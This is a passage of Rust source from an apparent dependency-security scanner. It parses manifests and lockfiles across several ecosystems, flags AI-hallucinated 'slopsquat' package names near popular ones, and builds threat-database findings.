        None => VersionIntent::Unspecified,
    }
}

/// Extract the package name from a `package-lock.json` v2/v3 path key — the
/// segment after the LAST `node_modules/`. The empty (root) key yields `None`.
fn package_lock_name_from_path(path_key: &str) -> Option<String> {
    if path_key.is_empty() {
        return None;
    }
    let tail = match path_key.rsplit_once("node_modules/") {
        Some((_, tail)) => tail,
        None => path_key,
    };
    let tail = tail.trim_matches('/');
    if tail.is_empty() {
        return None;
    }
    Some(tail.to_string())
}

/// Recursively collect a lockfile-v1 `dependencies` tree.
fn collect_lock_v1_deps(
    deps: &serde_json::Map<String, serde_json::Value>,
    seen: &mut BTreeSet<(String, Option<String>)>,
    out: &mut Vec<DeclaredDependency>,
) {
    for (name, meta) in deps {
        let declared_name = name.trim();
        if declared_name.is_empty() {
            continue;
        }
        let (name, alias, version) = npm_lock_identity(declared_name, meta);
        let dev = meta.get("dev").and_then(|v| v.as_bool()).unwrap_or(false);
        if seen.insert((name.clone(), version.clone())) {
            out.push(DeclaredDependency {
                name,
                alias,
                ecosystem: Ecosystem::Npm,
                // A lockfile pins a concrete resolved version.
                version: lock_version_intent(version),
                dev,
            });
        }
        if let Some(nested) = meta.get("dependencies").and_then(|v| v.as_object()) {
            collect_lock_v1_deps(nested, seen, out);
        }
    }
}

/// Resolve the target identity carried by an npm lockfile alias. Lockfile v2/3
/// normally exposes the real package in `meta.name`; v1 can encode the target
/// in a `version: "npm:target@version"` value. The install-path/dependency key
/// remains presentation-only alias metadata.
fn npm_lock_identity(
    declared_name: &str,
    meta: &serde_json::Value,
) -> (String, Option<String>, Option<String>) {
    let raw_version = meta.get("version").and_then(|value| value.as_str());
    if let Some((target, target_version)) = raw_version
        .and_then(|version| version.strip_prefix("npm:"))
        .and_then(split_npm_name_version)
        .filter(|(target, _)| npm_registry_name_is_structurally_safe(target))
    {
        return (
            target.to_string(),
            Some(declared_name.to_string()),
            target_version.map(str::to_string),
        );
    }

    // A v1 `dependencies` entry carries no `name` field: npm keys the install by
    // the map key alone. Honoring a differing `name` would let a crafted lock
    // rename a flagged package into a harmless identity, so the key stays
    // authoritative.
    (
        declared_name.to_string(),
        None,
        raw_version.map(str::to_string),
    )
}

/// Python `requirements.txt`: one PEP 508 specifier per line. Comments, blank
/// lines, and pip option lines (`-r`, `--index-url`, `-e`, …) are skipped; the
/// bare distribution name is extracted.
#[cfg(test)]
fn parse_requirements_txt(text: &str) -> Vec<DeclaredDependency> {
    parse_requirements_txt_ex(text).deps
}

/// The full outcome of parsing one requirements file (repo-0275): besides the
/// assessed dependencies, the `-r`/`--requirement` includes that must be
/// resolved from the verified project root, and the direct URL/VCS references
/// whose non-registry source must surface as a coverage gap even when the
/// package name was extractable.
#[derive(Debug, Default)]
pub(crate) struct RequirementsParseEx {
    pub deps: Vec<DeclaredDependency>,
    pub includes: Vec<String>,
    pub unsupported_sources: Vec<String>,
}

/// Extended requirements parser: dependencies plus follow-up sources.
fn parse_requirements_txt_ex(text: &str) -> RequirementsParseEx {
    let mut out = Vec::new();
    let mut includes = Vec::new();
    let mut unsupported_sources = Vec::new();
    for raw_line in text.lines() {
        // Strip an inline comment, then trim.
        let line = match raw_line.split_once(" #") {
            Some((before, _)) => before,
            None => raw_line,
        };
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        // Include directives pull another requirements file into the SAME
        // dependency set; silently skipping them under-reports the project.
        // The target is recorded for bounded, contained resolution by the
        // collector.
        for flag in ["-r", "--requirement", "-c", "--constraint"] {
            if let Some(rest) = line
                .strip_prefix(flag)
                .filter(|_| line.len() > flag.len())
                .filter(|rest| rest.starts_with(char::is_whitespace) || rest.starts_with('='))
            {
                let target = rest.trim_start_matches(['=', ' ', '\t']).trim();
                if !target.is_empty() {
                    includes.push(target.to_string());
                }
            }
        }
        // pip directive lines (`--index-url ...`, `-e .`) carry no registry
        // dependency.
        if line.starts_with('-') {
            continue;
        }
        // A direct URL / VCS install (`git+https://…` or a PEP 508 direct
        // reference `name @ https://…`) is not registry-verifiable; it must
        // surface as a coverage gap even when a name was extractable.
        if line.contains("://") || line.contains(" @ ") {
            unsupported_sources.push(line.to_string());
            if let Some((name, _)) = line.split_once(" @ ") {
                if let Some(name) = python_requirement_name(name.trim()) {
                    out.push(DeclaredDependency {
                        name,
                        alias: None,
                        ecosystem: Ecosystem::PyPI,
                        version: VersionIntent::Unspecified,
                        dev: false,
                    });
                }
            }
            continue;
        }
        if let Some(name) = python_requirement_name(line) {
            out.push(DeclaredDependency {
                name,
                alias: None,
                ecosystem: Ecosystem::PyPI,
                // Capture the PEP 508 version specifier so a real pin (`==1.4.0`)
                // is assessed (Exact/Constraint) instead of degrading to a
                // spurious "unresolved" warning; a bare name stays Unspecified.
                version: VersionIntent::from_pep440_specifier(&python_requirement_spec(line)),
                dev: false,
            });
        }
    }
    RequirementsParseEx {
        deps: out,
        includes,
        unsupported_sources,
    }
}

/// Extract the bare distribution name from a PEP 508 requirement line,
/// cutting at the first version operator, extras bracket, env-marker, or space.
fn python_requirement_name(line: &str) -> Option<String> {
    let name_end = line
        .find(|c: char| {
            matches!(
                c,
                '=' | '<' | '>' | '!' | '~' | '[' | ';' | ' ' | '\t' | '@' | '('
            )
        })
        .unwrap_or(line.len());
    let name = line[..name_end].trim();
    if name.is_empty() || !is_plausible_package_name(name) {
        None
    } else {
        Some(name.to_string())
    }
}

/// Extract the version specifier from a PEP 508 requirement line: the part after
/// the name and optional `[extras]`. Returns an empty string for a bare name (which
/// `from_pep440_specifier` maps to Unspecified). A `;` environment marker is KEPT in
/// the specifier so a marker-qualified requirement degrades to an unresolved
/// Constraint rather than a false exact pin.
fn python_requirement_spec(line: &str) -> String {
    // Drop any `[extras]` so its contents are not mistaken for a specifier. The
    // environment marker is KEPT: a marker-qualified requirement only applies under an
    // unsupported condition, so keeping the `;` makes the full PEP 440 exact-version
    // parser reject it and degrade to unresolved.
    let mut buf = String::with_capacity(line.len());
    let mut depth = 0u32;
    for c in line.chars() {
        match c {
            '[' => depth += 1,
            ']' => depth = depth.saturating_sub(1),
            _ if depth == 0 => buf.push(c),
            _ => {}
        }
    }
    // Drop an inline `#` comment (pip treats ` #` / `\t#` as a comment start): without this,
    // `malware==1.0.0 # pinned` carries the comment into the version token, so an EXACT pin
    // degrades to a Constraint/Unresolved - a confirmed Critical hit silently downgraded to
    // a Warn, and a safe pin (`malware==99.9.9 # not the bad one`) gets a spurious warn.
    let buf = match buf.split_once(" #").or_else(|| buf.split_once("\t#")) {
        Some((before, _)) => before.trim_end().to_string(),
        None => buf,
    };
    // Search for a version operator ONLY in the part before the `;` marker, so a
    // comparator INSIDE the marker (`python_version < "3.9"`) is not mistaken for the
    // dependency's version. When a real operator IS found before the marker, keep the
    // whole tail (marker included) so `from_pep440_specifier` still rejects the marker.
    let before_marker = buf.split(';').next().unwrap_or(buf.as_str());
    match before_marker.find(['=', '<', '>', '!', '~']) {
        Some(i) => buf[i..].trim().to_string(),
        None => String::new(),
    }
}

/// Python `pyproject.toml`: PEP 621 `[project].dependencies` /
/// `[project.optional-dependencies]`, plus Poetry's
/// `[tool.poetry.dependencies]` / `[tool.poetry.group.*.dependencies]`.
fn parse_pyproject_toml(text: &str) -> Option<Vec<DeclaredDependency>> {
    let doc = toml::from_str::<toml::Value>(text).ok()?;
    let mut out = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();

    let mut push =
        |name: &str, version: VersionIntent, dev: bool, out: &mut Vec<DeclaredDependency>| {
            let name = name.trim();
            if name.is_empty() || !is_plausible_package_name(name) {
                return;
            }
            // `python` is the interpreter constraint in Poetry tables, not a dep.
            if name.eq_ignore_ascii_case("python") {
                return;
            }
            if seen.insert(name.to_lowercase()) {
                out.push(DeclaredDependency {
                    name: name.to_string(),
                    alias: None,
                    ecosystem: Ecosystem::PyPI,
                    version,
                    dev,
                });
            }
        };

    // PEP 621 `[project].dependencies` — an array of requirement strings.
    if let Some(deps) = doc
        .get("project")
        .and_then(|p| p.get("dependencies"))
        .and_then(|d| d.as_array())
    {
        for item in deps {
            if let Some(req) = item.as_str() {
                if let Some(name) = python_requirement_name(req) {
                    let version =
                        VersionIntent::from_pep440_specifier(&python_requirement_spec(req));
                    push(&name, version, false, &mut out);
                }
            }
        }
    }
    // PEP 621 `[project.optional-dependencies]` — a table of named arrays.
    if let Some(groups) = doc
        .get("project")
        .and_then(|p| p.get("optional-dependencies"))
        .and_then(|d| d.as_table())
    {
        for arr in groups.values() {
            if let Some(items) = arr.as_array() {
                for item in items {
                    if let Some(req) = item.as_str() {
                        if let Some(name) = python_requirement_name(req) {
                            let version =
                                VersionIntent::from_pep440_specifier(&python_requirement_spec(req));
                            push(&name, version, true, &mut out);
                        }
                    }
                }
            }
        }
    }

    // Poetry `[tool.poetry.dependencies]` — a table keyed by name.
    let poetry = doc.get("tool").and_then(|t| t.get("poetry"));
    if let Some(deps) = poetry
        .and_then(|p| p.get("dependencies"))
        .and_then(|d| d.as_table())
    {
        for name in deps.keys() {
            // Poetry value specs (`^2.0`, `{ version = "^2.0" }`) are not modeled;
            // keep the name with an Unspecified intent.
            push(name, VersionIntent::Unspecified, false, &mut out);
        }
    }
    // Poetry dev groups + legacy `[tool.poetry.dev-dependencies]`.
    if let Some(groups) = poetry
        .and_then(|p| p.get("group"))
        .and_then(|g| g.as_table())
    {
        for group in groups.values() {
            if let Some(deps) = group.get("dependencies").and_then(|d| d.as_table()) {
                for name in deps.keys() {
                    push(name, VersionIntent::Unspecified, true, &mut out);
                }
            }
        }
    }
    if let Some(deps) = poetry
        .and_then(|p| p.get("dev-dependencies"))
        .and_then(|d| d.as_table())
    {
        for name in deps.keys() {
            push(name, VersionIntent::Unspecified, true, &mut out);
        }
    }

    Some(out)
}

/// Poetry `poetry.lock`: the `[[package]]` array carries exact resolved
/// versions, so locked dependencies are assessed as Exact pins instead of
/// degrading to the pyproject's unconstrained names. `None` on malformed TOML
/// so a broken lockfile is a parse failure, not an empty scan.
fn parse_poetry_lock(text: &str) -> Option<Vec<DeclaredDependency>> {
    let doc = toml::from_str::<toml::Value>(text).ok()?;
    let mut out = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();
    if let Some(packages) = doc.get("package").and_then(|p| p.as_array()) {
        for package in packages {
            let Some(name) = package.get("name").and_then(|n| n.as_str()) else {
                continue;
            };
            let name = name.trim();
            if name.is_empty() || !is_plausible_package_name(name) {
                continue;
            }
            let version = package.get("version").and_then(|v| v.as_str());
            let dev = package
                .get("category")
                .and_then(|c| c.as_str())
                .is_some_and(|c| c == "dev");
            if seen.insert(name.to_ascii_lowercase()) {
                out.push(DeclaredDependency {
                    name: name.to_string(),
                    alias: None,
                    ecosystem: Ecosystem::PyPI,
                    version: version
                        .map(|v| VersionIntent::Exact(v.to_string()))
                        .unwrap_or(VersionIntent::Unspecified),
                    dev,
                });
            }
        }
    }
    Some(out)
}

/// Rust `Cargo.toml`: `[dependencies]`, `[build-dependencies]`,
/// `[dev-dependencies]`, and the same three under any `[target.*]` table.
fn parse_cargo_toml(text: &str) -> Option<Vec<DeclaredDependency>> {
    let doc = toml::from_str::<toml::Value>(text).ok()?;
    let mut out = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();

    let mut collect =
        |table: Option<&toml::Value>, dev: bool, out: &mut Vec<DeclaredDependency>| {
            let Some(table) = table.and_then(|t| t.as_table()) else {
                return;
            };
            for (name, spec) in table {
                let name = name.trim();
                if name.is_empty() || !is_plausible_package_name(name) {
                    continue;
                }
                // A `package = "real-name"` rename: score the real crate name.
                let real_name = spec
                    .as_table()
                    .and_then(|t| t.get("package"))
                    .and_then(|p| p.as_str())
                    .unwrap_or(name);
                if !is_plausible_package_name(real_name) {
                    continue;
                }
                let version = spec.as_str().map(str::to_string).or_else(|| {
                    spec.as_table()
                        .and_then(|t| t.get("version"))
                        .and_then(|v| v.as_str())
                        .map(str::to_string)
                });
                if seen.insert(real_name.to_string()) {
                    out.push(DeclaredDependency {
                        name: real_name.to_string(),
                        alias: None,
                        ecosystem: Ecosystem::Crates,
                        // A Cargo.toml requirement is a SemVer range: a plain `1.0.193` is
                        // a caret requirement (^1.0.193); only `=1.0.193` is an exact pin.
                        // Use from_cargo_version so the manifest scanner resolves the real
                        // installed version (deps.dev), matching the CLI cargo path, rather
                        // than pinning the literal token as Exact.
                        version: version
                            .map(|v| VersionIntent::from_cargo_version(&v))
                            .unwrap_or(VersionIntent::Unspecified),
                        dev,
                    });
                }
            }
        };

    collect(doc.get("dependencies"), false, &mut out);
    collect(doc.get("build-dependencies"), false, &mut out);
    collect(doc.get("dev-dependencies"), true, &mut out);

    // `[target.<cfg>.dependencies]` and friends.
    if let Some(targets) = doc.get("target").and_then(|t| t.as_table()) {
        for target in targets.values() {
            collect(target.get("dependencies"), false, &mut out);
            collect(target.get("build-dependencies"), false, &mut out);
            collect(target.get("dev-dependencies"), true, &mut out);
        }
    }

    Some(out)
}

/// Go `go.mod`: `require` directives, both single-line and block form. The
/// module path is taken as the package name.
fn parse_go_mod(text: &str) -> Vec<DeclaredDependency> {
    let mut out = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();
    let mut in_require_block = false;

    for raw in text.lines() {
        // Strip a trailing `// comment`.
        let line = match raw.split_once("//") {
            Some((before, _)) => before,
            None => raw,
        };
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if in_require_block {
            if line == ")" {
                in_require_block = false;
                continue;
            }
            if let Some(dep) = go_mod_require_entry(line) {
                if seen.insert(dep.name.clone()) {
                    out.push(dep);
                }
            }
            continue;
        }
        if line == "require (" || line.starts_with("require (") {
            in_require_block = true;
            continue;
        }
        if let Some(rest) = line.strip_prefix("require ") {
            if let Some(dep) = go_mod_require_entry(rest.trim()) {
                if seen.insert(dep.name.clone()) {
                    out.push(dep);
                }
            }
        }
    }
    out
}

/// Parse one `go.mod` require entry (`module version`); the caller already
/// stripped any trailing `// indirect` comment.
fn go_mod_require_entry(entry: &str) -> Option<DeclaredDependency> {
    let mut parts = entry.split_whitespace();
    let module = parts.next()?;
    if module.is_empty() || module == "(" {
        return None;
    }
    let version = parts.next().map(str::to_string);
    Some(DeclaredDependency {
        name: module.to_string(),
        alias: None,
        ecosystem: Ecosystem::Go,
        // go.mod pins a concrete module version (e.g. `v1.2.3`).
        version: version
            .map(|v| VersionIntent::from_go_version(&v))
            .unwrap_or(VersionIntent::Unspecified),
        dev: false,
    })
}

/// Ruby `Gemfile`: `gem "name"` directives. A gem inside a `group :development`
/// / `:test` block is tagged `dev = true`.
fn parse_gemfile(text: &str) -> Vec<DeclaredDependency> {
    let mut out = Vec::new();
    let mut seen: BTreeSet<String> = BTreeSet::new();
    // Stack of open `… do` blocks; bool = is-dev-group. EVERY do/end is tracked
    // (not only `group`) so a nested non-dev block closing inside a dev group
    // does not wrongly clear the dev tag.
    let mut block_stack: Vec<bool> = Vec::new();

    for raw in text.lines() {
        // Strip a `#` comment.
        let line = match raw.split_once('#') {
            Some((before, _)) => before,
            None => raw,
        };
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if line == "end" {
            block_stack.pop();
            continue;
        }
        if line.ends_with(" do") || line == "do" {
            let is_dev_group = line.strip_prefix("group ").is_some_and(|rest| {
                let lower = rest.to_lowercase();
                lower.contains("development") || lower.contains("test")
            });
            block_stack.push(is_dev_group);
            continue;
        }
        if let Some((name, version)) = gemfile_gem_spec(line) {
            if seen.insert(name.clone()) {
                out.push(DeclaredDependency {
                    name,
                    alias: None,
                    ecosystem: Ecosystem::RubyGems,
                    version,
                    dev: block_stack.iter().any(|&is_dev| is_dev),
                });
            }
        }
    }
    out
}

/// Extract the gem name and version intent from a `gem "name", "<spec>", ...` Gemfile line.
/// The version is the quoted token that DIRECTLY follows the name (`gem "x", "= 1.0"`); an
/// option hash (`gem "x", :require => false`) carries no version, so the intent is
/// Unspecified.
fn gemfile_gem_spec(line: &str) -> Option<(String, VersionIntent)> {
    let rest = line.strip_prefix("gem ")?.trim_start();
    let quote = match rest.chars().next()? {
        '"' => '"',
        '\'' => '\'',
        _ => return None,
    };
    // Split on the quote char: parts = ["", name, sep, version, ...]. A version is present
    // only when `sep` (between the name's closing quote and the next opening quote) is just
    // a comma - otherwise the next quoted token is an option value, not a version.
    let parts: Vec<&str> = rest.split(quote).collect();
    let name = parts.get(1)?.trim();
    if name.is_empty() || !is_plausible_package_name(name) {
        return None;
    }
    let version = match (parts.get(2), parts.get(3)) {
        (Some(sep), Some(spec)) if sep.trim() == "," => VersionIntent::from_gem_version(spec),
        _ => VersionIntent::Unspecified,
    };
    Some((name.to_string(), version))
}

/// `true` when `name` is shaped like a real package name. Deliberately
/// permissive — it rejects only clearly-not-a-name strings.
fn is_plausible_package_name(name: &str) -> bool {
    if name.is_empty() || name.len() > 214 {
        return false;
    }
    // ASCII alphanumerics plus the separators ecosystems allow (scopes and Go
    // module paths legitimately contain `/`).
    name.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '@' | '/' | '+'))
}

/// The deterministic slopsquat verdict for one dependency.
///
/// *Slopsquatting* is a plausible-but-fake package name an LLM is likely to
/// hallucinate. This is advisory, not confirmed-malicious, so it is
/// conservative: it fires only when a name is unknown to the threat DB AND
/// looks AI-hallucinated AND sits near a real popular name.
///
/// The enum makes the two valid states the only representable ones:
/// `Suspicious` always carries its reasons and anchor, so [`findings_for`]
/// needs no fallback for a missing anchor.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SlopsquatAssessment {
    /// The dependency is not slopsquat-suspicious.
    Clear,
    /// The dependency is slopsquat-suspicious.
    Suspicious {
        /// Inspectable, plain-language reasons the heuristic fired; non-empty.
        reasons: Vec<String>,
        /// The real popular package the suspicious name sits near (always present).
        near_popular: String,
    },
}

impl SlopsquatAssessment {
    /// The not-suspicious verdict.
    fn clear() -> Self {
        SlopsquatAssessment::Clear
    }

    /// `true` when the dependency is slopsquat-suspicious.
    pub fn is_suspicious(&self) -> bool {
        matches!(self, SlopsquatAssessment::Suspicious { .. })
    }
}

// Hand-written `Serialize` preserves the pre-enum `--format json` shape:
// `{"suspicious": bool, "reasons": [...], "near_popular": "…"}` (the last only
// when suspicious), so a report consumer sees no change.
impl Serialize for SlopsquatAssessment {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        use serde::ser::SerializeStruct;
        match self {
            SlopsquatAssessment::Clear => {
                let mut st = serializer.serialize_struct("SlopsquatAssessment", 2)?;
                st.serialize_field("suspicious", &false)?;
                st.serialize_field("reasons", &Vec::<String>::new())?;
                st.end()
            }
            SlopsquatAssessment::Suspicious {
                reasons,
                near_popular,
            } => {
                let mut st = serializer.serialize_struct("SlopsquatAssessment", 3)?;
                st.serialize_field("suspicious", &true)?;
                st.serialize_field("reasons", reasons)?;
                st.serialize_field("near_popular", near_popular)?;
                st.end()
            }
        }
    }
}

/// Common English words an LLM strings together when hallucinating a
/// descriptive-but-fake package name (`aws-helper-utils`, `data-parser-tool`).
/// A name built mostly from these generic words — and unknown to the threat
/// DB — has the textbook slopsquat shape.
const HALLUCINATION_FILLER_WORDS: &[&str] = &[
    "helper",
    "helpers",
    "utils",
    "util",
    "utility",
    "utilities",
    "tool",
    "tools",
    "toolkit",
    "lib",
    "libs",
    "library",
    "core",
    "common",
    "shared",
    "client",
    "sdk",
    "api",
    "wrapper",
    "manager",
    "handler",
    "parser",
    "builder",
    "factory",
    "service",
    "services",
    "provider",
    "adapter",
    "connector",
    "plugin",
    "module",
    "framework",
    "engine",
    "kit",
    "starter",
    "boot",
    "easy",
    "simple",
    "fast",
    "smart",
    "auto",
    "pro",
    "plus",
    "extended",
    "enhanced",
    "advanced",
    "modern",
    "official",
    "secure",
    "async",
    "data",
    "json",
    "http",
    "rest",
    "config",
];

/// Ecosystem-language prefixes an LLM tacks onto a hallucinated name
/// (`python-requests-helper`, `node-fetch-utils`, `go-redis-client`).
const HALLUCINATION_LANG_PREFIXES: &[&str] = &[
    "python", "py", "node", "js", "nodejs", "go", "golang", "rust", "ruby", "rb", "java",
];

/// Assess whether a declared dependency is slopsquat-suspicious. Pure and
/// total; the DB is consulted read-only (no network/filesystem).
///
/// All three layers required:
/// 1. Unknown to the threat DB (known-popular / confirmed-typosquat names are
///    handled by their own stronger findings).
/// 2. AI-hallucinated name shape (see [`hallucinated_name_shape`]).
/// 3. Near a real popular name — one edit away, or embedding a popular name as
///    a `-`/`_` token (the `<popular>-helper` shape).
pub fn slopsquat(
    name: &str,
    name_vs_popular: &NameVsPopular,
    db: Option<&ThreatDb>,
    ecosystem: Ecosystem,
) -> SlopsquatAssessment {
    // Layer 1 — must be unknown (known-popular / confirmed-typosquat names are
    // real or covered elsewhere).
    match name_vs_popular {
        NameVsPopular::KnownPopular => return SlopsquatAssessment::clear(),
        NameVsPopular::NearPopular { .. } | NameVsPopular::Unknown => {}
    }

    let mut reasons: Vec<String> = Vec::new();

    // Layer 2 — does the NAME look AI-hallucinated?
    let shape = hallucinated_name_shape(name);
    if let Some(reason) = &shape {
        reasons.push(reason.clone());
    }

    // Layer 3 — is it NEAR a real popular name?
    let mut near_popular: Option<String> = None;
    if let NameVsPopular::NearPopular { popular_name, .. } = name_vs_popular {
        near_popular = Some(popular_name.clone());
        reasons.push(format!(
            "the name is one edit from the real popular package '{popular_name}'"
        ));
    } else if let Some(token_hit) = popular_token_in_name(name, db, ecosystem) {
        reasons.push(format!(
            "the name embeds the real popular package '{token_hit}' as a word — \
             the shape of a hallucinated companion package"
        ));
        near_popular = Some(token_hit);
    }

    // Fire only when BOTH a hallucinated shape AND a near-popular anchor are
    // present — either alone is too weak (keeps false positives low). When both
    // hold, `near_popular` is `Some` by construction.
    match (shape.is_some(), near_popular) {
        (true, Some(near_popular)) => SlopsquatAssessment::Suspicious {
            reasons,
            near_popular,
        },
        _ => SlopsquatAssessment::Clear,
    }
}

/// If `name` is shaped like an AI-hallucinated package name, return a
/// plain-language reason; otherwise `None`. Three recognised shapes: a
/// language prefix on a descriptive name, mostly-filler-word tokens, or an
/// unusually long multi-segment name (4+ tokens).
fn hallucinated_name_shape(name: &str) -> Option<String> {
    let lower = name.to_lowercase();
    // Tokenize on package-name separators, dropping any scope.
    let bare = lower.rsplit('/').next().unwrap_or(&lower);
    let tokens: Vec<&str> = bare
        .split(['-', '_', '.'])
        .filter(|t| !t.is_empty())
        .collect();
    if tokens.len() < 2 {
        // A single-token name is not a composed, descriptive shape.
        return None;
    }

    let filler_count = tokens
        .iter()
        .filter(|t| HALLUCINATION_FILLER_WORDS.contains(t))
        .count();
    let lang_prefix = tokens
        .first()
        .map(|t| HALLUCINATION_LANG_PREFIXES.contains(t))
        .unwrap_or(false);

    // Shape A — a language prefix on a multi-token descriptive name.
    if lang_prefix && tokens.len() >= 3 {
        return Some(format!(
            "the name begins with the language prefix '{}' and stacks {} descriptive \
             tokens — a shape LLMs produce for plausible-but-fake packages",
            tokens[0],
            tokens.len()
        ));
    }

    // Shape B — most tokens are generic filler words.
    if tokens.len() >= 2 && filler_count >= 2 && filler_count * 2 >= tokens.len() {
        return Some(format!(
            "{filler_count} of the name's {} tokens are generic filler words \
             ({}) — the hallmark of an LLM-generated descriptive name",
            tokens.len(),
            tokens
                .iter()
                .filter(|t| HALLUCINATION_FILLER_WORDS.contains(t))
                .copied()
                .collect::<Vec<_>>()
                .join(", ")
        ));
    }

    // Shape C — 4+ tokens with at least one filler word (a filler word is also
    // required because real packages are occasionally long).
    if tokens.len() >= 4 && filler_count >= 1 {
        return Some(format!(
            "the name stacks {} '-'/'_'-separated tokens including filler words — \
             real packages are rarely this descriptively long",
            tokens.len()
        ));
    }

    None
}

/// If one of `name`'s `-`/`_` tokens is itself a known-popular package (and the
/// whole name is not that package), return it. Catches the `<popular>-helper`
/// slopsquat shape; the token must be >= 3 chars so short tokens don't match.
fn popular_token_in_name(name: &str, db: Option<&ThreatDb>, eco: Ecosystem) -> Option<String> {
    let db = db?;
    let lower = name.to_lowercase();
    let bare = lower.rsplit('/').next().unwrap_or(&lower);
    let tokens: Vec<&str> = bare.split(['-', '_']).filter(|t| t.len() >= 3).collect();
    // A single-token name *is* its token, not an embedding — require composition.
    if tokens.len() < 2 {
        return None;
    }
    for token in tokens {
        if token == bare {
            continue;
        }
        if db.is_popular_package(eco, token) {
            return Some(token.to_string());
        }
    }
    None
}

/// A complete, explainable risk assessment of one declared dependency.
#[derive(Debug, Clone, Serialize)]
pub struct DependencyAssessment {
    /// The dependency as declared in the manifest.
    pub dependency: DeclaredDependency,
    /// The manifest file the dependency was declared in (scan-root-relative
    /// when the scan was given a directory).
    pub manifest: String,
    /// The deterministic `package_risk` factor breakdown for this package.
    pub risk: RiskBreakdown,
    /// The slopsquat heuristic verdict.
    pub slopsquat: SlopsquatAssessment,
    /// The constraint-aware threat-DB assessment for this dependency's
    /// `(ecosystem, name, version-intent)`. A serializable summary, never a
    /// `ThreatMatch`. Omitted from JSON when there is no record so a clean
    /// report gains no `"no_record"` noise.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub threat_assessment: Option<PackageThreatAssessment>,
    /// `true` when a policy allowlist entry suppressed this dependency's
    /// findings (the assessment is still reported, for transparency).
    pub allowlisted: bool,
}

/// Build the Medium/Warn finding for a dependency whose malicious-package
/// version could not be resolved (an unpinned/range manifest entry over a
/// version-specific record, or a constraint that overlaps the affected
/// versions). Advises pinning to a known non-affected version.
fn unresolved_dependency_finding(
    dep: &DeclaredDependency,
    manifest: &str,
    summary: &crate::threatdb::ThreatMatchSummary,
    affected_versions: &[String],
) -> Finding {
    let affected_list = if affected_versions.is_empty() {
        "unknown".to_string()
    } else {
        affected_versions.join(", ")
    };
    let declared = dep
        .version
        .as_version_str()
        .map(|v| format!("declared as '{v}'"))
        .unwrap_or_else(|| "declared without a version".to_string());
    Finding {
        rule_id: RuleId::ThreatUnresolvedMaliciousPackage,
        severity: Severity::Medium,
        title: format!(
            "Unresolved malicious {} dependency: {}",
            dep.ecosystem, dep.name
        ),
        description: format!(
            "The {} dependency '{}' {declared} in {} is flagged as malicious by {} for \
             specific versions ({affected_list}), but the request could not be resolved to a \
             definite version. Pin an exact non-affected version (or remove the dependency) to \
             clear this warning.",
            dep.ecosystem, dep.name, manifest, summary.source_label,
        ),
        evidence: vec![Evidence::ThreatIntel {
            source: summary.source_label.clone(),
            threat_type: "unresolved_malicious_package".to_string(),
            confidence: summary.confidence,
            reference: summary.reference_url.clone(),
        }],
        human_view: None,
        agent_view: None,
        mitre_id: None,
        custom_rule_id: None,
    }
}

/// Build the [`Finding`]s a single [`DependencyAssessment`] produces, reusing
/// the existing package-supply-chain [`RuleId`]s. An allowlisted dependency
/// produces no findings. `policy` carries the `package_policy` thresholds for
/// the `PackagePolicy*` rule paths (`&Policy::default()` keeps the baseline).
pub fn findings_for(
    assessment: &DependencyAssessment,
    policy: &crate::policy::Policy,
) -> Vec<Finding> {
    if assessment.allowlisted {
        return Vec::new();
    }

    let mut findings = Vec::new();
    let dep = &assessment.dependency;
    let manifest = &assessment.manifest;

    // 0 — constraint-aware threat-DB assessment (A1e). An exact/all-versions
    // hit dominates and stands alone (returns); an unresolved or intersecting
    // constraint emits the Medium/Warn but falls through, since the name may
    // ALSO be a typosquat or near-popular.
    match &assessment.threat_assessment {
        Some(PackageThreatAssessment::ExactMatch(summary)) => {
            findings.push(Finding {
                rule_id: RuleId::ThreatMaliciousPackage,
                severity: crate::rules::threatintel::confidence_to_severity(summary.confidence),
                title: format!("Known malicious {} dependency: {}", dep.ecosystem, dep.name),
                description: format!(
                    "The {} dependency '{}' declared in {} is flagged as malicious by {}. {}",
                    dep.ecosystem,
                    dep.name,
                    manifest,
                    summary.source_label,
                    if summary.all_versions_malicious {
                        "All versions are affected."
                    } else {
                        "Specific version(s) affected."
                    }
                ),
                evidence: vec![Evidence::ThreatIntel {
                    source: summary.source_label.clone(),
                    threat_type: "malicious_package".to_string(),
                    confidence: summary.confidence,
                    reference: summary.reference_url.clone(),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            });
            return findings;
        }
        Some(PackageThreatAssessment::ConstraintIntersectsAffected {
            summary,
            affected_versions,
        }) => {
            findings.push(unresolved_dependency_finding(
                dep,
                manifest,
                summary,
                affected_versions,
            ));
        }
        Some(PackageThreatAssessment::Unresolved {
            summary,
            affected_versions,
            ..
        }) => {
            findings.push(unresolved_dependency_finding(
                dep,
                manifest,
                summary,
                affected_versions,
            ));
        }
        Some(PackageThreatAssessment::ConstraintExcludesAffected)
        | Some(PackageThreatAssessment::NoRecord)
        | None => {}
    }

    // 1 — confirmed malicious typosquat from the threat DB; stands alone.
    if let Some(target) = &assessment.risk.malicious_typosquat_of {
        findings.push(Finding {
            rule_id: RuleId::ThreatPackageTyposquat,
            severity: Severity::High,
            title: format!("Confirmed typosquat dependency: {} → {}", dep.name, target),
            description: format!(
                "The {} dependency '{}' declared in {} is a confirmed typosquat of the \
                 popular package '{}' (source: local threat database). Risk score \
                 {}/100 ({}).",
                dep.ecosystem,
                dep.name,
                manifest,
                target,
                assessment.risk.score,
                assessment.risk.risk_level,
            ),
            evidence: vec![Evidence::Text {
                detail: format!(
                    "manifest={manifest} package={} ecosystem={} typosquat_of={target}",
                    dep.name, dep.ecosystem
                ),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
        return findings;
    }

    // 2 — slopsquat-suspicious (AI-hallucinated name near a popular package).
    // The `Suspicious` variant carries the anchor and reasons directly.
    if let SlopsquatAssessment::Suspicious {
        reasons,
        near_popular,
    } = &assessment.slopsquat
    {
        findings.push(Finding {
            rule_id: RuleId::ThreatSuspiciousPackage,
